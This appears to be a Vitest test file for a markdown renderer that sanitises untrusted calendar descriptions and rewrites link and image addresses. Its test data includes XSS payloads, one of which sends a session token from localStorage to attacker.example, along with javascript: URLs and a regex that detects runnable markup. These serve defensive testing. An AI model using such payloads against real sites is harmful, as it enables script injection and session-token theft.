import { describe, expect, it, vi } from 'vitest';

// The real module reads `window.location`, which a node test has none of.
vi.mock('@/api-url', () => ({
    apiUrl: 'https://mory.invalid/api/',
    apiFilesUrl: 'https://mory.invalid/api/files/',
}));

import { renderMarkdown } from '@/markdown';

// What makes markup run: a script, a handler, a URL that is a script, or a document of its own.
const RUNNABLE = /<script|<iframe|<object|<embed|\son[a-z]+=|javascript:/i;

describe('renderMarkdown', () => {
    // A subscribed calendar's description is someone else's text, rendered inside mory where the
    // session token is in reach of anything that runs.
    it.each([
        '<img src="x" onerror="fetch(\'https://attacker.example/\' + localStorage.token)">',
        '<script>alert(1)</script>',
        '<a href="javascript:alert(1)">join</a>',
        '[join](javascript:alert(1))',
        '<svg><a href="javascript:alert(1)"><text>join</text></a></svg>',
        '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
        '<object data="javascript:alert(1)"></object>',
        '<form><button formaction="javascript:alert(1)">join</button></form>',
    ])('renders untrusted %s with nothing that runs', async (attack) => {
        const html = String(await renderMarkdown(attack, { untrusted: true }));
        expect(html).not.toMatch(RUNNABLE);
    });

    it('keeps the markup a feed formats its descriptions with', async () => {
        const html = String(await renderMarkdown(
            'Join <a href="https://meet.example/x">the call</a><br><b>Bring</b> the [agenda](https://example.com/a).',
            { untrusted: true },
        ));
        expect(html).toContain('<a href="https://meet.example/x" referrerpolicy="no-referrer">the call</a>');
        expect(html).toContain('<br>');
        expect(html).toContain('<b>Bring</b>');
        expect(html).toContain('<a href="https://example.com/a" referrerpolicy="no-referrer">agenda</a>');
    });

    // An image loads as the description opens, and sent with the page's address told whoever wrote
    // it where this mory is.
    it('sends the address of no page someone else\'s markup is shown in', async () => {
        const html = String(await renderMarkdown(
            '<img src="https://attacker.example/p.png"> ![pixel](//attacker.example/q.png) [agenda](https://example.com/a)',
            { untrusted: true },
        ));
        expect(html.match(/<img [^>]*referrerpolicy="no-referrer"/g)).toHaveLength(2);
        expect(html).toMatch(/<a href="https:\/\/example.com\/a" referrerpolicy="no-referrer">agenda<\/a>/);

        const own = String(await renderMarkdown('![photo](https://example.com/p.png)'));
        expect(own).not.toContain('referrerpolicy');
    });

    it('leaves an untrusted mermaid diagram as the code it was written as', async () => {
        const html = String(await renderMarkdown('```mermaid\ngraph TD\n    A-->B\n```', { untrusted: true }));
        expect(html).toContain('language-mermaid');
        expect(html).not.toContain('<svg');
    });

    // The user's own raw HTML is a feature of their notes, and stays one.
    it('renders the raw HTML of a note as written', async () => {
        const html = String(await renderMarkdown('<span style="color: red">red</span>'));
        expect(html).toContain('<span style="color: red">red</span>');
    });

    it('gives each link the address the caller makes of it', async () => {
        const linkHref = (href: string) => href.startsWith('/') ? `/app/note${href}` : undefined;
        const html = String(await renderMarkdown(
            '[Markdown](/a.md) <a href="/b.md">raw</a> [away](https://example.com/c.md) ![image](/d.png)',
            { linkHref },
        ));
        expect(html).toContain('<a href="/app/note/a.md">Markdown</a>');
        expect(html).toContain('<a href="/app/note/b.md">raw</a>');
        expect(html).toContain('<a href="https://example.com/c.md">away</a>');
        expect(html).toContain('src="/d.png"');
    });

    it('leaves the links as written for a caller that makes no address of them', async () => {
        const html = String(await renderMarkdown('[Markdown](/a.md)'));
        expect(html).toContain('<a href="/a.md">Markdown</a>');
    });

    it('gives each file the page loads into itself the address the caller makes of it', async () => {
        const embedSrc = (src: string) => src.startsWith('/') ? `/app/files${src}` : undefined;
        const html = String(await renderMarkdown([
            '![Markdown](/a.png) <img src="/b.png"> ![away](https://example.com/c.png) [link](/d.png)',
            '',
            '<iframe src="/e.html"></iframe>',
            '<video poster="/f.png"><source src="/g.mp4"></video>',
            '<object data="/h.pdf"></object>',
        ].join('\n'), { embedSrc }));
        expect(html).toContain('src="/app/files/a.png"');
        expect(html).toContain('src="/app/files/b.png"');
        expect(html).toContain('src="https://example.com/c.png"');
        expect(html).toContain('<a href="/d.png">link</a>');
        expect(html).toContain('<iframe src="/app/files/e.html">');
        expect(html).toContain('<video poster="/app/files/f.png"><source src="/app/files/g.mp4"></video>');
        expect(html).toContain('<object data="/app/files/h.pdf">');
    });

    it('leaves the images as written for a caller that makes no address of them', async () => {
        const html = String(await renderMarkdown('![photo](a.png)'));
        expect(html).toContain('src="a.png"');
    });
});
